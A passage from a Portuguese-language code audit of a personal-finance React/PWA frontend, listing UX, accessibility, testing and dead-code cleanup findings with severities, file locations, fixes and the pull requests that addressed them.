- **Problema:** banner sobre a barra inferior e o FAB, sem safe-area; `z-[2000]` acima dos modais (`z-[1000]`).
- **Impacto:** aparece sobre um lançamento em edição e o reload forçado em 2 s descarta o formulário; checagem a cada 60 s é agressiva.
- **Correção:** `bottom: calc(5.5rem + env(safe-area-inset-bottom))` abaixo de `lg`; não exibir com modal aberto (`body.quick-launch-open`); reload por conta do `updateServiceWorker(true)` com timeout só como fallback longo; intervalo de 15–30 min + `visibilitychange`.

#### UX-M-14 — Ações só visíveis em hover ficam inacessíveis no toque; download que abre em vez de baixar
**Severidade:** BAIXO · **Status:** Corrigido no PR #521 (renomear espaço visível em `hover: none`; downloads do chat via blob autenticado com `aria-label`; fechar dos modais de planos/investimentos com 44 px e rótulo) · **Origem:** features-c
- **Onde:** `features/familia/FamiliaPage.tsx:229-234` (renomear espaço, `opacity-0 group-hover`), `:218`; `features/agente/AgenteChatPage.tsx:219-226` (baixar imagem), `:221, 234` (atributo `download` ignorado em link cross-origin), `:276-281` e `:296-303` (sem `aria-label`); botão fechar dos modais de planos/investimentos.
- **Impacto:** no celular o admin não consegue renomear o espaço nem baixar a imagem gerada pelo agente.
- **Correção:** ícones sempre visíveis em `@media (hover: none)`; `aria-label`; download via blob autenticado (já existe `anexos-api.baixar`).

#### UX-M-15 — Grades de KPI deixam card órfão e cards com altura sobrando
**Severidade:** BAIXO · **Status:** Corrigido no PR #520 (último card ímpar ocupa a linha no grid de 2 colunas; faixa de KPIs das contas com 3 itens) · **Origem:** telas
- **Onde:** `components/layout/SummaryCard.tsx` (`min-height`).
- **Correção:** no mobile, faixa horizontal rolável de KPIs compactos (~72 px) ou último card em `col-span-2`; reduzir `min-height`.
- **Evidência:** `a-contas-pagar-mobile.png` (5 cards em 2 colunas), `b-planos-mobile.png`, `b-investimentos-mobile.png`, `a-movimentacoes-mobile-full.png`, `a-faturas-desktop.png` (cards de 140 px para um número).

#### UX-M-16 — Extrato no mobile: sem acesso ao detalhe pelo card, área vazia e paginação quebrando linha
**Severidade:** BAIXO · **Status:** Corrigido no PR #521 (card abre o detalhe; ação oculta não ocupa linha; "Carregar mais" no lugar da paginação no celular) · **Origem:** telas, financeiro
- **Onde:** `fin/MovimentacoesPage.tsx:625` (ação "Detalhar" com `mobileRole: 'hidden'` e sem `onRowClick`).
- **Problema:** card com ~130 px vazios e só o ícone de olho; o relatório de leitura estática aponta que, com a ação oculta e sem clique no card, não há como abrir o detalhe no celular; "Próxima" cai para a linha de baixo na paginação.
- **Correção:** card inteiro clicável e remoção da linha do ícone; paginação mobile "‹ 1/1 ›" (seletor de tamanho no sheet de filtros).
- **Evidência:** `a-movimentacoes-mobile-full.png`, `a-contas-pagar-mobile-full.png`, `b-cartoes-mobile.png`.

#### UX-M-17 — Logout a um toque, sem confirmação, ao lado do avatar
**Severidade:** BAIXO · **Status:** Corrigido no PR #520 ("Sair" dentro do menu do avatar e no fim do drawer) · **Origem:** telas
- **Onde:** `layouts/NeonLedgerLayout.tsx:253-266`.
- **Correção:** no mobile, manter "Sair" só no drawer (já existe, `:497-505`); no desktop, menu no avatar.
- **Evidência:** qualquer `*-mobile.png` (botão vermelho de 36 px no canto superior direito).

#### UX-M-18 — Detalhe da fatura: barra de ações estoura em telas estreitas
**Severidade:** BAIXO · **Status:** Corrigido no PR #520 · **Origem:** financeiro
- **Onde:** `fin/FaturaDetailPage.tsx:275-314` (badge + até 3 botões + "Voltar" em `flex shrink-0` sem `flex-wrap`).
- **Correção:** `flex-wrap` ou ações secundárias em menu.

### 3.9 Acessibilidade

#### A11Y-01 — Modais feitos à mão sem `role="dialog"`, foco preso nem Esc
**Severidade:** MÉDIO · **Status:** Aberto · **Origem:** financeiro, features-c, features-b
- **Onde:** `FAF/SummarySidebar.tsx:27, 72, 119, 163, 206, 248, 288, 335`; `FAF/DuplicateAlertModal.tsx:24`; `FAF/FaturaIndisponivelModal.tsx:15`; `fin/LiquidarModal.tsx:137`; `fin/ReembolsoModal.tsx:122-127` (tem role, mas não prende foco nem fecha com Esc); 5 modais caseiros de `features/planos/PlanosPage.tsx` e `features/investimentos/InvestimentosPage.tsx` (também sem clique fora); diálogo de duplicidade em `features/cadastros/MasterDataFormPage.tsx:668-717`.
- **Problema:** existe `components/feedback/ConfirmDialog` (e `QuickAddModal`) que resolve foco/Esc/aria, mas não é usado nesses pontos.
- **Impacto:** com teclado/leitor de tela o foco fica atrás do modal.
- **Correção:** adotar `ConfirmDialog`/`QuickAddModal` (ou o hook de A11Y-03).

#### A11Y-02 — Rótulos não associados aos campos e controles sem nome/estado acessível
**Severidade:** MÉDIO · **Status:** Aberto · **Origem:** financeiro, features-b, ui-base
- **Onde:** labels sem `htmlFor`/`id`: `fin/FinancialAccountFormPage.tsx:65, 75, 85, 95, 107`; `FAF/GeneralInfoSection.tsx:181, 200, 227`; `FAF/TermsValueSection.tsx:115, 127, 147, 171`; `FAF/PaymentSection.tsx:49, 77, 101, 127, 138`; `FAF/RateioSection.tsx:50, 67`; `FAF/RecurrenceSection.tsx:64, 74, 109, 121`; `fin/ReembolsoModal.tsx:164, 256, 268, 279, 291, 303`; `fin/LiquidarModal.tsx:162, 193, 210, 222, 235`; todos os `<label className={formLabelClass}>` de `features/cadastros/quick-add/*.tsx`; `features/relatorios/relatorios-components.tsx:19, 45`; `components/quick-launch/QuickLaunchButton.tsx:831, 857, 880` (os dois `CurrencyInput` em `:858, :1085` e a descrição ficam sem nome acessível); `components/layout/FilterField.tsx:120-128`.
- **Sem nome/estado:** switch "Já liquidada?" (`FAF/TermsValueSection.tsx:86-102`); excluir rateio (`FAF/RateioSection.tsx:83-90`); `ToggleOption`/`RadioOption` sem `role`/`aria-checked` (`fin/LiquidarModal.tsx:440, 475`); buscas (`fin/FinancialAccountListPage.tsx:842`, `fin/MovimentacoesPage.tsx:498`); checkboxes da importação (`fin/ImportarFaturaModal.tsx:221`, `fin/ImportarFaturaPage.tsx:197`).
- **Impacto:** leitor de tela anuncia campos sem nome; tocar no rótulo não foca o campo; os testes recorrem a placeholder/`getAllByRole('textbox')[n]`.
- **Correção:** `useId()` + `htmlFor` (ou `aria-label`) nos wrappers; um `FormField` único (PROD-06).

#### A11Y-03 — Drawer mobile e bottom-sheet de filtros sem semântica/controle de modal
**Severidade:** MÉDIO · **Status:** Aberto · **Origem:** ui-base
- **Onde:** drawer em `layouts/NeonLedgerLayout.tsx:396-510` (sem `role="dialog"`/`aria-modal`, Esc, focus trap, retorno de foco, scroll-lock; fechar `:412-418` sem `aria-label`); colapsáveis `:309-327` e `:444-462` sem `aria-expanded` e com `<h3>` dentro de `<button>`; quatro `<nav>` sem `aria-label` (`:190, :300, :439, :512`); sheet em `components/layout/FilterCard.tsx:38-92` (tem `role="dialog"`, mas sem Esc, foco inicial/trap, scroll-lock; fechar `:54-60` sem `aria-label`).
- **Problema:** três implementações de modal com níveis diferentes de acessibilidade; só `ConfirmDialog` e `QuickLaunchModal` tratam foco/Esc.
- **Impacto:** foco continua atrás do drawer; o fundo rola por baixo do sheet; botões "X" anunciados sem nome.
- **Correção:** extrair de `ConfirmDialog` um hook `useModalBehavior(ref, {open, onClose})` e um `Sheet`/`Drawer` base; `<h3><button aria-expanded aria-controls>`; `aria-label` nos navs.

#### A11Y-04 — Selects customizados e menu de paginação sem teclado nem papéis ARIA; lógica triplicada
**Severidade:** MÉDIO · **Status:** Aberto · **Origem:** ui-base
- **Onde:** `components/layout/SelectFilter.tsx:55-97`; `components/layout/MultiSelectFilter.tsx:83-168` (`:97-114` aninha `span role="button"` dentro de `<button>`); `components/data/AppDataTable.tsx:316-353`; `components/filters/SavedViewsDropdown.tsx:59-133` (`:108-122` aninha `<button>` em `<button>`; excluir só em `group-hover`).
- **Problema:** nenhum trata Esc/setas/Home/End nem tem `aria-haspopup`/`role="listbox"`/`aria-selected`; os dropdowns são `absolute` dentro do sheet com `overflow-y-auto` e ficam cortados no mobile; `CheckIcon`/`ChevronIcon` copiados em 3 arquivos.
- **Impacto:** inoperáveis por teclado; excluir visão invisível em touch e no foco.
- **Correção:** `useDropdown` + `<Listbox>` base; no mobile dentro do sheet, opções inline; em `SavedViewsDropdown`, linha com dois botões irmãos e excluir sempre visível em touch.

#### A11Y-05 — Contraste abaixo do mínimo e tipografia de 10 px como padrão de rótulo
**Severidade:** MÉDIO · **Status:** Aberto · **Origem:** ui-base, telas
- **Onde/valores (WCAG):** `placeholder:text-outline/40` sobre `surface-container` = 1,6:1 (`components/forms/FormPrimitives.tsx:8,11`); `text-outline/50` = 1,83:1 (`components/forms/ComboBox.tsx:350`, `DateInput.tsx:455`); `text-on-surface-variant/50` = 2,6:1 (`components/layout/FilterCard.tsx:146`, `MultiSelectFilter.tsx:131`, `components/quick-launch/QuickLaunchButton.tsx:302,318`); `/60` ≈ 3,0:1 (`QuickLaunchButton.tsx:1007,1061`, `components/attachments/AttachmentsSection.tsx:162`); `--color-outline` sobre `surface` = 3,94:1; polegar branco sobre trilho `bg-primary` = 1,44:1 (`FormPrimitives.tsx:49-50`, `QuickLaunchButton.tsx:1144-1150`); rodapé do PDF `#9ca3af` sobre branco = 2,54:1 (`shared/export/printReportShared.ts:37`); drawer com `rgba(43,245,142,0.55)` (`layouts/NeonLedgerLayout.tsx:482`); "Anterior/Próxima" desabilitados em verde-escuro sobre verde-escuro. `text-[10px]` aparece 131 vezes em `src/**/*.tsx` (168 somando 9/10/11 px), inclusive nos rótulos da bottom nav (`NeonLedgerLayout.tsx:523`).
- **Problema:** rótulos de 9–11 px em maiúsculas com tracking largo são o estilo dominante (1.130 nós de texto com 10 px e 289 com 11 px nas capturas mobile).
- **Correção:** placeholder em `on-surface-variant` ≥ 70% (≥ 4,5:1); token de rótulo de 12 px (11 px no desktop) substituindo `text-[10px]`; polegar do switch `bg-on-primary` quando ligado; itens inativos do drawer em `--color-on-surface-variant` (≈ 7:1).
- **Evidência:** `a-contas-pagar-mobile-full.png`, `x-drawer-menu-mobile.png`, campo `tiny` em `_report-*-mobile.json`.

#### A11Y-06 — Tooltip só com mouse; `ExportButton` com rótulo duplicado e erro silencioso
**Severidade:** MÉDIO · **Status:** Aberto · **Origem:** ui-base
- **Onde:** `components/ui/Tooltip.tsx:66` (só `onMouseEnter/Leave`; sem foco, `role="tooltip"`, `aria-describedby`, Esc), `:23-48` (posição não limitada à viewport); `layouts/NeonLedgerLayout.tsx:338-357` (links da sidebar recolhida só com ícone, sem `aria-label`); `components/data/ExportButton.tsx:73-75` (`catch {}`), `:86-88` (`aria-label` = "Exportar Exportar").
- **Impacto:** sidebar recolhida por teclado não mostra o nome dos itens; exportação que falha (rede, 500, 50 mil linhas) só para o spinner.
- **Correção:** Tooltip com foco/blur, `role="tooltip"`, clamp horizontal; `aria-label={item.label}` nos links; `notify('error', 'Falha ao exportar', getApiErrorMessage(e))`; `aria-label` coerente.

### 3.10 Testes

#### TST-01 — Testes orientados a cobertura fixam comportamento errado ou não protegem o comportamento real
**Severidade:** BAIXO · **Status:** Parcial (PR #516: `PageState` vazio coberto, testes "string não vazia" removidos, títulos "covers … branch" trocados por comportamento, teste de `FilterCard` sem depender do texto do ícone; os testes ligados a API-01/BUG-01, `LiquidarModal`, mocks do `QuickLaunchButton` e o E2E 390×844 ficam com os lotes desses bugs) · **Origem:** financeiro, ui-base, features-b
- **Onde:** `fin/module-config.test.tsx:407-414` (afirma os nomes de campo errados de API-01); `fin/FinancialAccountListPage.period.test.tsx:286-312` (não verifica os inputs de data); `fin/LiquidarModal.test.tsx:236-240` (só checa o texto "Total"); títulos "covers … branch (line 140)" (`fin/FinancialAccountFormPage.test.tsx:575`, `fin/FinancialAccountListPage.test.tsx:788-844`, `fin/MovimentacoesPage.test.tsx:571-725`); `components/quick-launch/QuickLaunchButton.test.tsx:10-56` e `.prod.test.tsx` (mockam `ComboBox`, `DateInput`, `CurrencyInput`); `components/data/ExportButton.test.tsx:46-57` (mocka `window.open` devolvendo janela, impossível com `noopener`); `components/layout/FilterCard.test.tsx:116-125` ("é uma string não vazia"); `MultiSelectFilter.test.tsx:20,31`; `PageState.test.tsx` (não cobre `empty`); `layouts/NeonLedgerLayout.test.tsx:235`; `features/cadastros/MasterDataListPage.test.tsx:22-29` (a largura depende da quantidade de ações, não do rótulo); testes de dashboard e `features/relatorios/relatorios-helpers.test.ts:255` (datas com `toISOString`, espelhando BUG-01).
- **Correção:** ao corrigir cada bug, reescrever o teste para afirmar o contrato (payload de receber com os dois ids; data local às 22h com `vi.setSystemTime`; item ativo da bottom nav em `/contas-pagar`; ordenação client-side). Um E2E Playwright em 390×844 para "lançar despesa" cobre o conjunto real ComboBox + DateInput + CurrencyInput.

#### TST-02 — Páginas sem nenhum teste
**Severidade:** BAIXO · **Status:** Corrigido no PR #516 (FamiliaPage, AceitarConvitePage, ConciliacaoListPage, ConciliacaoDetailPage, MovimentacaoDetailPage; as demais já tinham testes) · **Origem:** features-c, financeiro (sem severidade na origem)
- **Onde:** `AgenteChatPage`, `WhatsappVinculoPage`, `AlertasConfigPage`, `FamiliaPage`, `AceitarConvitePage`, `SimuladorCompraPage`, `ConciliacaoListPage`, `ConciliacaoDetailPage`, `NovaConciliacaoModal`, `AuthCallbackPage`, `ImportarFaturaPage`, `MovimentacaoDetailPage`; `NovaCompraPlanejadaPage` tem 7 testes, só de criação.
- **Impacto:** as três primeiras concentram os achados de segurança (SEG-01, SEG-02, BUG-35); `AuthCallbackPage` é onde falta a validação de SEG-03.
- **Correção:** cobrir ao menos os fluxos tocados pelas correções das ondas 1 e 2.

#### TST-03 — CI serial com trabalho repetido, gate Sonar inerte e E2E fora do build de produção
**Severidade:** MÉDIO · **Status:** Corrigido no PR #516 (`concurrency`, jobs paralelos, cache do Playwright, E2E também contra `vite preview` do build com `tests/e2e/prod-build.spec.ts`, job do Sonar removido até haver secrets) · **Origem:** core
- **Onde:** `/.github/workflows/ci.yml:40-42, 75-77, 108-110` (cadeia `lint → test → e2e → sonar`), `:26, 57, 92` (3× `npm ci`), `:95` (Chromium sem cache), `:119-124`, `:142-144` (sem secrets, só um `echo`); `/playwright.config.ts:8,25` (1 worker, dev server).
- **Problema:** tempo total = soma dos jobs; sem `concurrency`; os E2E rodam contra `npm run dev -- --mode e2e`, sem exercitar build de produção, service worker nem CSP de produção.
- **Impacto:** pipelines duplicadas; regressões que só existem no build (CSP, SW, chunks — ex.: BUG-08) passam.
- **Correção:** `concurrency` com `cancel-in-progress`; `test` e `e2e` em paralelo; cache de `~/.cache/ms-playwright`; E2E contra `vite preview` do artefato; remover o job do Sonar enquanto não houver secrets.

#### TST-04 — Fixtures copiadas inteiras em cada teste
**Severidade:** BAIXO · **Status:** Corrigido no PR #516 (`test-fixtures.ts` com `makeItem`/`makeImportacao`; 1.398 → ~1.000 linhas com um caso a mais) · **Origem:** features-c (sem severidade na origem)
- **Onde:** `features/importacoes-whatsapp/ImportacaoWhatsappDetailPage.test.tsx` (1.391 linhas para 8 casos).
- **Correção:** um builder de fixture reduziria para ~400 linhas.

### 3.11 Limpeza de arquivos / CSS morto

#### LMP-01 — `theme.css`: ~297 de 349 classes não são usadas (≈2.600 de 3.141 linhas)
**Severidade:** ALTO · **Status:** Corrigido no PR #507 e no PR #520 (regras restantes sem uso removidas; CSS específico movido para junto das telas: login, revisão de importação, markdown do agente) · **Origem:** ui-base
- **Onde:** `styles/theme.css` — `.admin-layout*` (185-283), `.dashboard-*` (311-362, 950-1236, 1776-2012), `.page-state` (365-372), `.entity-form-shell*` e `.master-data-list-page*` (374-436), `.list-summary-card*` (442-480; manter só `.list-summary-cards`), `.faturas-*` (482-645, 1238-1774, 2965-2971), `.fatura-detail-page*` (647-843), `.neon-data-table*` (850-944), `.finance-value--*` (2180-2190), `.movimentacoes-*` (2201-2585), `.compra-planejada-form-page` (2588-2590; a classe existe em 1 arquivo — conferir antes), `.financial-native-field*` (2776-2815, 2973-2976), `.recorrencias-*` (2817-2963) e os trechos nos `@media` (1716-1774, 2633-2774); bloco `:root` duplicado (`:66-100`); `min-width` conflitante para `.review-table-shell .ant-table` (`:946-948` × `:2174-2177`, vale o segundo); glow global `.ant-btn-primary` (`:2192-2199`).
- **Problema:** verificado com `grep -rF` de cada classe em `src`, `index.html` e `tests`: zero referências (os "hits" de prefixo são `data-testid` e nomes de arquivo exportado). São ~60 KB de CSS morto no bundle crítico, com 196 `!important` e 187 `rgba()` hardcoded que parecem "o design system".
- **Em uso (não remover):** `safe-px/safe-pb`, `quick-launch-open`, `login-page*` (só `AceitarConvitePage`), `review-*`, `totalizador-card`, `agent-markdown`, `cf-form-control` (uma regra), `data-table-empty/error`, `list-summary-cards`, bloco `@media print`, overrides `.ant-select-dropdown`; componentes `GlassCard`/`NeonBadge` (3 consumidores).
- **Correção:** reduzir a `@theme`, base, safe-area, `quick-launch-open`, overrides antd ainda válidos e `@media print`; mover `review-*`, `agent-markdown`, `login-page*`, `totalizador-card` para CSS ao lado dos donos. Risco baixo — validar com capturas/E2E.

#### LMP-02 — `public/sw.js` é um worker legado que só roda em dev e aponta para ícone inexistente
**Severidade:** BAIXO · **Status:** Corrigido no PR #517 (`public/sw.js` só importa `push-handler.js`; `check-pwa-assets` valida isso) · **Origem:** core, features-c, telas
- **Onde:** `/public/sw.js:13-14` (`/logo192.png` não existe; `scripts/check-pwa-assets.mjs:29` proíbe essa referência em `push-handler.js`); `features/alertas/AlertasConfigPage.tsx:23, 193, 251` (registra `/sw.js`); `/eslint.config.js:83-90`.
- **Problema:** quase idêntico a `public/push-handler.js`; no build é sobrescrito pelo `sw.js` do Workbox (confirmado no `dist/` pelo relatório `core`), então em dev o push usa um arquivo duplicado e divergente.
- **Correção:** reduzir a `importScripts('/push-handler.js')` ou remover e ligar `devOptions.enabled` para testar push.

#### LMP-03 — Dependências sem uso e desatualizadas
**Severidade:** BAIXO · **Status:** Corrigido no PR #517 (removidas `@tanstack/react-virtual`, `date-fns`, `@tailwindcss/container-queries`, `@tailwindcss/forms` e `autoprefixer`; PostCSS só com `@tailwindcss/postcss`) · **Origem:** core
- **Onde:** `/package.json:30,33` (`@tanstack/react-virtual`, `date-fns`: zero imports), `:50-51` (`@tailwindcss/container-queries`, `@tailwindcss/forms`: sem `@plugin`), `:62` (`autoprefixer`, redundante com `@tailwindcss/postcss` v4, referenciado em `/postcss.config.js:4`).
- **Estado:** `npm audit --omit=dev`: 0 vulnerabilidades; `npm outdated`: tudo em minor/patch atrás (axios, antd, react, vite, react-router); majors disponíveis sem urgência (vitest 5, vite-plugin-pwa 2, typescript 7, jsdom 31, @hookform/resolvers 7).
- **Correção:** remover as quatro primeiras; testar a remoção do autoprefixer.

#### LMP-04 — Código morto em `features/financeiro`
**Severidade:** BAIXO · **Status:** Corrigido no PR #517 · **Origem:** financeiro (sem severidade na origem)
- **Onde:** `fin/FaturasPage.tsx:67-74` (`buildInitialFilters`); `fin/RecurrenceListPage.tsx:141` (`exportColumns`), `:92-93` (`resumo.total`/`valorTotal` não exibidos); `fin/MovimentacoesPage.tsx:50-55` (`isPwa` local — também apontado por ui-base e core), `:368-377` (`exportColumns` "para fallback CSV"); `fin/module-config.tsx`: `columns` (`:563-571, :680-688`), `formDescription`, `listDescription` (sempre `''`), `gerarOcorrencias`, `pausarRecorrencia`, `encerrarRecorrencia` (só testes), `statusOptions`/`statusFilterOptions` (`:150-159, 759`), campo `recorrenciaGerarAteData`, `loadResponsavelOptions` (`:334-344`, mesma consulta de `loadPagadorOptions`), `buildResponsaveisPayload` (duplicata após API-01); `FAF/field-classes.ts:8` (`nativeFieldClass`; `nativeFieldWithPaddingClass` é alias idêntico); `fin/FinancialAccountListPage.tsx:167, 171` (prop `embedded`), `:695-696` (div vazia); `FAF/SummarySidebar.tsx:495, 503, 636, 792` (checagens `id !== 'novo'` mortas), `:386` (`isValid` sem uso); `FAF/TermsValueSection.tsx:69-71` (`handleParcelaModeToggle` é só repasse); uma entre `fin/ImportarFaturaPage.tsx` e `fin/ImportarFaturaModal.tsx` (BUG-04).
- **Correção:** remover.

#### LMP-05 — Código morto em cadastros, dashboard e relatórios
**Severidade:** BAIXO · **Status:** Corrigido no PR #517 (o `BankIconPicker` virou seletor de símbolos acessível) · **Origem:** features-b (sem severidade na origem)
- **Onde:** `features/cadastros/module-config.tsx:880-941` (62 linhas que reatribuem os mesmos valores), `:103-104` (`listDescription`/`formDescription` não renderizados); `features/cadastros/MasterDataListPage.tsx:159-161` (`setFiltersState` é só repasse); `features/cadastros/BankIconPicker.tsx:20-22, 30, 75-82` (`BANK_LOGOS` vazio e ramo `hasLogos` inalcançável); `features/cadastros/MasterDataFormPage.tsx:557-559` (`min`/`max`/`step` em input de texto), `:519-523` (`addNewLabel` sem `onAddNew`); `features/dashboard/components/DashboardKpiGrid.tsx:10-13, 51-58` (`trend`); `DashboardPendingActions.tsx:11` (`onLiquidar`); `DashboardTransactionList.tsx:82-92`; `DashboardOperationalAgenda.tsx:25-27`; `features/relatorios/use-report-data.ts:29-30` (`deferredContasGerenciaisSearch`/`deferredResponsaveisSearch`); `features/cadastros/PessoaResumoFinanceiroPage.tsx` (página sem link de entrada — BUG-16).
- **Correção:** remover.

#### LMP-06 — Código morto nas demais features
**Severidade:** BAIXO · **Status:** Corrigido no PR #517 (o `sortBy` de Importações do WhatsApp foi mantido: o backend aceita `SortBy`) · **Origem:** features-c (sem severidade na origem)
- **Onde:** `features/fechamento/useMonthClosingChecklist.ts` (137 linhas) + teste (189 linhas): nenhum import fora do próprio teste; aponta rotas (`/agenda?status=VENCIDA`) que a Agenda não suporta; `features/conciliacao/conciliacao-fatura-form.ts:122-124` (`aplicarCampoEmLote`, só testes); `features/investimentos/InvestimentosPage.tsx:476-477, 487` (`totalAplicado`/`totalAtual` descartados com `void`); `features/compras-planejadas/ComprasPlanejadasListPage.tsx:307` (`exportColumns`), `:126` (`useMemo` trivial), `:32, 36` (imports de tipo sem uso); `features/simulador/SimuladorCompraPage.tsx:235-239` (ramo inalcançável); `features/importacoes-whatsapp/ImportacoesWhatsappPage.tsx:253-254` (`sortBy`/`sortDirection` sem coluna ordenável); `features/seguranca/ApiKeysPage.tsx:40-44` e `ConfiguracaoLlmPage.tsx:74-78` (`setState` no cleanup de unmount não tem efeito).
- **Correção:** remover. (`comprasPlanejadasApi.atualizar` passa a ser usado com BUG-05.)

#### LMP-07 — Código morto na base de UI
**Severidade:** BAIXO · **Status:** Corrigido no PR #517 (ícones de filtro compartilhados; `size` da tabela passa a controlar a densidade; `children` do `ConfirmDialog` mantido para ARQ-03) · **Origem:** ui-base (sem severidade na origem)
- **Onde:** `components/data/AppDataTable.tsx`: `size` (`:76`), `responsive`/`ellipsis` (`:47-48`) declarados e ignorados, ramo duplicado em `renderSortIcon` (`:216-232`), `style` duplicado no `<th>` (`:631` e `:638`), `role="table"` redundante (`:619`), `DropdownChevron` (`:235-241`) duplicando `CheckIcon`/`ChevronIcon` de `SelectFilter.tsx`/`MultiSelectFilter.tsx`; `components/data/IconActionButton.tsx:13,24` (prop `type`); `components/filters/SavedViewsDropdown.tsx:17` (`dropdownRef`), `:22` (desestrutura só para descartar); `components/feedback/ConfirmDialog.tsx:10,118` (prop `children` sem consumidores); `layouts/NeonLedgerLayout.tsx:20-47` (chaves órfãs de `navIcons`); `constants/navigation.ts` (`NavItem.icon` nunca lido).
- **Correção:** remover.

#### LMP-08 — Código morto no core
**Severidade:** BAIXO · **Status:** Parcial (PR #517: removidos `setToken`, `useFamiliaAtual`, estado morto do app-shell, `useNotificationCount`, rotas placeholder e `recorrencias.listarAtivas`. `permissions/setPermissions` ficam para SEG-09, na onda de segurança) · **Origem:** core (sem severidade na origem)
- **Onde:** `store/auth-store.ts`: `permissions`, `setPermissions`, `setToken` (só em teste), `useFamiliaAtual`; `store/app-shell-store.ts`: `collapsed`, `setCollapsed`, `useSidebarCollapsed` (o layout usa estado próprio em `localStorage`, `layouts/NeonLedgerLayout.tsx:53,140`); `store/notification-store.ts:30` (`useNotificationCount`); `routes/route-definitions.tsx:33` (`placeholderRouteObjects` vazio) e o spread em `routes/router.tsx:137`; `services/http/financeiro-api.ts:195` (`recorrencias.listarAtivas`); `test/query-helpers.tsx:1` (`import React`).
- **Correção:** remover (ou preencher `permissions` ao resolver SEG-09).

#### LMP-09 — Arquivos soltos na raiz e script quebrado
**Severidade:** BAIXO · **Status:** Corrigido no PR #517 · **Origem:** core, ui-base, telas (sem severidade na origem)
- **Onde:** `/coverage_stderr.txt` (log de 5 testes falhando, commitado em 26/08; nenhuma referência); `/.branch-sync` (conteúdo `synced`; nenhuma referência); `/scripts/security-check.sh` (não referenciado em `package.json` nem no CI; quebrado: `echo "Audit passed" -ForegroundColor Green` é resto de PowerShell, `if [ $? -ne 0 ]` inalcançável com `set -e`, `npm outdated` encerra com erro).
- **Correção:** remover os dois arquivos; remover ou reescrever o script.

#### LMP-10 — BOM UTF-8 no início de arquivos
**Severidade:** BAIXO · **Status:** Corrigido no PR #517 · **Origem:** features-b, features-c, ui-base, core (sem severidade na origem)
- **Onde:** `styles/theme.css` (antes do `@import`), `components/data/ExportButton.tsx`, `components/ui/Button.tsx`, `components/filters/SavedViewsDropdown.tsx`, `components/quick-launch/QuickLaunchButton.tsx`, `features/cadastros/PessoaResumoFinanceiroPage.tsx`, `features/dashboard/components/DashboardPendingActions.tsx` e `.test.tsx`, `features/conciliacao/NovaConciliacaoModal.tsx`, `features/conciliacao/ConciliacaoListPage.tsx`, `features/simulador/SimuladorCompraPage.tsx`, `features/simulador/usePurchaseSimulator.ts`, `features/fechamento/useMonthClosingChecklist.ts`, `routes/route-definitions.tsx`, `services/http/conciliacoes-api.ts`, `services/http/pessoas-api.ts`, `types/anexos.ts`, `types/conciliacao.ts` (o relatório `core` estima ~15 arquivos além dos seus).
- **Correção:** remover os BOMs em commit único.

#### LMP-11 — Documentação desatualizada
**Severidade:** BAIXO · **Status:** Corrigido no PR #517 (README e AGENTS reescritos, `.env.example` atualizado, documentos históricos em `docs/historico/`, Central de pendências atrás de `VITE_PRODUCT_PENDING_ENABLED` também na rota) · **Origem:** core, ui-base, telas (sem severidade na origem)
- **Onde:**
  - `/README.md:3-4` (badges apontam para outro repositório e para `frontend-ci.yml`; o workflow é `ci.yml`), `:6-17, 61-72` (stack sem TanStack Query, Tailwind, PWA/Workbox, Playwright, recharts; 10 das ~35 rotas; sem `pwa:check`, `test:e2e`, `contracts:check`, `typecheck`), `:12` e `/docs/00_BOOTSTRAP_FRONTEND.md:10` (UI descrita como "Ant Design"), `:76` ("70% branches"; `vitest.config.ts:26` exige 80), `:77` ("SonarQube integrado"; o scan é pulado).
  - `/AGENTS.md:24` (regra de `src/types/` diverge da prática `ApiContract<Api.X>`; a fonte é `contracts/openapi.json`, não o Swagger vivo).
  - `/.env.example`: falta `VITE_PRODUCT_PENDING_ENABLED` (`constants/navigation.ts:23`; `/docs/NEG06_PENDING_CENTER.md` diz que a flag "redireciona rota", mas `routes/router.tsx:61-64` registra `/pendencias` incondicionalmente); descreve o modo `X-Debug-User` que o CORS do backend não aceita (API-05).
  - `/docs/00_PROGRESS.md` (linhas 12, 58, 80, 102; diário de 178 linhas com entradas "em andamento" de setembro); `/docs/IMPLEMENTATION_PLAN_2026_09.md` (itens "pendentes" já em develop); `/docs/QUALITY_DELIVERY.md:23-24`, `/docs/SECURITY_IMPLEMENTATION.md:23`, `/docs/REPORTS_IMPLEMENTATION.md:28`, `/docs/NEG06_PENDING_CENTER.md:13`, `/docs/NEG07_CASH_HEALTH.md`, `/docs/NEG08_ANOMALIES.md:27`, `/docs/PLANNED_PURCHASE_PHOTOS.md:13`, `/docs/EVOLUCAO_PRODUTO_2026_09.md:32` (terminam com "gates/publicação pendentes" para entregas integradas).
  - `/docs/SECURITY_IMPLEMENTATION.md:9-11` (afirma isolamento de sessão sem cobrir storage — SEG-01), `:14` (justifica entradas de CSP que o redirect não usa — SEG-06).
  - `/docs/EVOLUCAO_PRODUTO_2026_09.md:3` (referencia `docs/38_…` e `docs/39_…`, que ficam em outro repositório).
  - `/docs/CONCILIACAO_FATURA_20260915.md`, `/docs/BRADESCO_OCR_IMAGEM_20260925.md`, `/docs/FATURAS_MULTIBANCO_20260925.md` (regras de backend duplicadas no front).
  - `/docs/FIX_LIST_WIDTH_2026_10_15.md`, `/docs/LAYOUT_LISTAS_ROLLBACK_2026_10_15.md` (instrui rollback via `financial-list-layout.css`, arquivo inexistente), `/docs/SHARED_TABLE_STANDARD_2026_10_15.md` (afirma ordenação preservada e "21 arquivos consumidores"; são 20 e 5 exibem ordenação sem efeito — BUG-09).
  - `/docs/99_PROGRESS_TEMPLATE.md` e `/docs/00_BOOTSTRAP_FRONTEND.md` (template e checklist já cumpridos).
- **Correção:** manter README (corrigido), AGENTS, `API_CONTRACT_IMPLEMENTATION`, `SECURITY_IMPLEMENTATION`, `REPORTS_IMPLEMENTATION` e `SHARED_TABLE_STANDARD` como referência viva; mover o resto para `docs/historico/` ou apagar.

#### LMP-12 — Comentários e textos internos que divergem do código
**Severidade:** BAIXO · **Status:** Corrigido no PR #517 e no PR #520 (comentário de cabeçalho do `theme.css` reescrito) · **Origem:** financeiro, features-b, features-c, ui-base (sem severidade na origem)
